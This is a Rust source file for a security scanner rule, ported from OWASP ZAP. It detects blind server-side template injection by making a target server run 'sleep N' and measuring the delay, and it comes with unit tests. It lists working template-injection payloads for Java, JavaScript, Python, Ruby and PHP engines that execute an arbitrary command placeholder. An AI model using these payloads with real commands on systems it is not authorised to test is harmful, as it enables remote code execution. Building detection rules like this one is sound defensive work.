//! Server-side template injection (blind), time-based.
//!
//! Ported from OWASP ZAP's `SstiBlindScanRule` (zap-extensions `ascanrules`,
//! plugin 90036, Apache-2.0) by way of brainproxy's
//! `scan/active/rules/injection/ssti_blind.rs` (Apache-2.0).
//!
//! Only the time-based variant is ported: a template payload that runs
//! `sleep N` for a range of engines (Java, JavaScript, Python, Ruby, PHP),
//! confirmed over the engine's [`timing`](crate::timing) helper. ZAP's
//! out-of-band callback variant (HIGH/INSANE, `curl`/`wget` to an OAST URL) is
//! out of scope: it needs an out-of-band listener. Intrusive (it makes the
//! server wait).

use std::time::Duration;

use oxytalon_model::{Confidence, Severity};

use super::super::common::point;
use crate::probe::{BoxFuture, Response};
use crate::rule::{ActiveRule, AlertDef, Category, Cx, RuleScope};
use crate::timing::{self, Timing};

static ALERT: AlertDef = AlertDef {
    alert_ref: "90036",
    name: "Server Side Template Injection (Blind)",
    severity: Severity::High,
    confidence: Confidence::High,
    cwe: 1336,
    wasc: 20,
    description: "When the user input is inserted in the template instead of being used as argument in rendering it is \
        evaluated by the template engine. Depending on the template engine it can lead to remote code execution.",
    solution: "Instead of inserting the user input in the template, use it as rendering argument.",
    references: &["https://portswigger.net/research/server-side-template-injection"],
};

static ALERTS: [&AlertDef; 1] = [&ALERT];

const SECONDS: &str = "X_SECONDS_X";
const COMMAND: &str = "X_COMMAND_X";

const JAVA_PAYLOADS: &[&str] = &[
    r#"<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("X_COMMAND_X") }"#,
    "#set($engine=\"\")\n\
     #set($proc=$engine.getClass().forName(\"java.lang.Runtime\").getRuntime().exec(\"X_COMMAND_X\"))\n\
     #set($null=$proc.waitFor())\n\
     ${null}",
];
const JAVASCRIPT_PAYLOADS: &[&str] = &[
    "{{= global.process.mainModule.require('child_process').execSync('X_COMMAND_X').toString() }}",
    "<%= global.process.mainModule.require('child_process').execSync('X_COMMAND_X').toString()%>",
    "#{global.process.mainModule.require('child_process').execSync('X_COMMAND_X').toString()}",
    r#"{{range.constructor("return eval(\"global.process.mainModule.require('child_process').execSync('X_COMMAND_X').toString()\")")()}}"#,
];
const PYTHON_PAYLOADS: &[&str] = &[
    r#"{{"".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get("__builtins__").get("__import__")("subprocess").check_output("X_COMMAND_X")}}"#,
    r#"${__import__("subprocess").check_output("X_COMMAND_X", shell=True)}"#,
    r#"{{__import__("subprocess").check_output("X_COMMAND_X", shell=True)}}"#,
];
const RUBY_PAYLOADS: &[&str] = &["<%=%x(X_COMMAND_X)%>", "#{%x(X_COMMAND_X)}"];
const PHP_PAYLOADS: &[&str] = &[r#"{system("X_COMMAND_X")}"#];

const LANGUAGES: [&[&str]; 5] = [
    JAVA_PAYLOADS,
    JAVASCRIPT_PAYLOADS,
    PYTHON_PAYLOADS,
    RUBY_PAYLOADS,
    PHP_PAYLOADS,
];

fn payload_format(p: &str) -> String {
    p.replace(COMMAND, "sleep X_SECONDS_X")
}

fn payload_for(format: &str, secs: u64) -> String {
    format.replace(SECONDS, &secs.to_string())
}

pub struct SstiBlind;

impl ActiveRule for SstiBlind {
    fn id(&self) -> &'static str {
        "active/ssti-blind"
    }
    fn name(&self) -> &'static str {
        "Server Side Template Injection (Blind)"
    }
    fn zap_plugin_id(&self) -> u32 {
        90036
    }
    fn cwe(&self) -> u32 {
        1336
    }
    fn wasc(&self) -> u32 {
        20
    }
    fn category(&self) -> Category {
        Category::Injection
    }
    fn alerts(&self) -> &'static [&'static AlertDef] {
        &ALERTS
    }
    fn scope(&self) -> RuleScope {
        RuleScope::Param
    }
    fn intrusive(&self) -> bool {
        true
    }
    fn scan<'a>(&'a self, cx: &'a Cx<'a>) -> BoxFuture<'a, ()> {
        Box::pin(async move {
            let (param, _) = point(cx);
            for payloads in LANGUAGES {
                for p in payloads {
                    if cx.stopped() {
                        return;
                    }
                    let format = payload_format(p);
                    if let Some((payload, resp)) =
                        confirm(cx, |secs| payload_for(&format, secs)).await
                    {
                        let finding = ALERT.raise(Some(param.clone()), "").payload(payload);
                        cx.report(finding, &resp);
                        return;
                    }
                }
            }
        })
    }
}

async fn confirm(cx: &Cx<'_>, make: impl Fn(u64) -> String) -> Option<(String, Response)> {
    const ROUNDS: usize = 2;
    for &secs in timing::delays(cx.strength()) {
        let delay = Duration::from_secs(secs);
        let mut rounds = Vec::new();
        let mut last_slow = None;
        let mut payload = String::new();
        for _ in 0..ROUNDS {
            if cx.stopped() {
                return None;
            }
            payload = make(secs);
            let slow = cx.send_payload_delayed(&payload, delay).await.ok()?;
            let control = cx.send_payload(&make(0)).await.ok()?;
            rounds.push((slow.duration, control.duration));
            last_slow = Some(slow);
        }
        if timing::attributable(delay, &rounds) == Timing::Confirmed {
            return Some((payload, last_slow?));
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::points::{PointKind, PointOptions, points};
    use crate::policy::{Strength, Threshold};
    use crate::probe::FakeProbe;
    use crate::raw::target;

    fn resp(secs: u64) -> Response {
        let mut r = Response::new(
            200,
            vec![("Content-Type".into(), "text/html".into())],
            b"ok".to_vec(),
        );
        r.duration = Duration::from_millis(secs * 1000 + 30);
        r
    }

    async fn scan_rule(detect: impl Fn(&str) -> u64 + Send + Sync + 'static) -> usize {
        let raw = b"GET /s?name=bob HTTP/1.1\r\nHost: h\r\n\r\n".to_vec();
        let pts = points(&raw, &PointOptions::default());
        let point = pts
            .into_iter()
            .find(|p| p.kind == PointKind::Query)
            .unwrap();
        let probe = FakeProbe::new(move |raw| {
            let t = target(raw);
            let v = t.split("name=").nth(1).unwrap_or("");
            Ok(resp(detect(&crate::encode::url_decode(v))))
        });
        let base = {
            let mut r = Response::new(200, vec![], b"ok".to_vec());
            r.duration = Duration::from_millis(30);
            r
        };
        let cx = Cx::new(
            &probe,
            raw,
            base,
            Some(point),
            Strength::Low,
            Threshold::Low,
        );
        SstiBlind.scan(&cx).await;
        cx.take_findings().len()
    }

    #[tokio::test]
    async fn sleeping_template_is_found() {
        let n = scan_rule(|p| {
            p.find("sleep ")
                .and_then(|i| p[i + 6..].split(|c: char| !c.is_ascii_digit()).next())
                .and_then(|s| s.parse::<u64>().ok())
                .unwrap_or(0)
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn safe_app_is_quiet() {
        let n = scan_rule(|_| 0).await;
        assert_eq!(n, 0);
    }

    #[test]
    fn payloads() {
        assert_eq!(
            payload_for(&payload_format(RUBY_PAYLOADS[1]), 2),
            "#{%x(sleep 2)}"
        );
        assert_eq!(
            payload_for(&payload_format(PHP_PAYLOADS[0]), 1),
            "{system(\"sleep 1\")}"
        );
        assert_eq!(LANGUAGES.iter().map(|l| l.len()).sum::<usize>(), 12);
    }
}
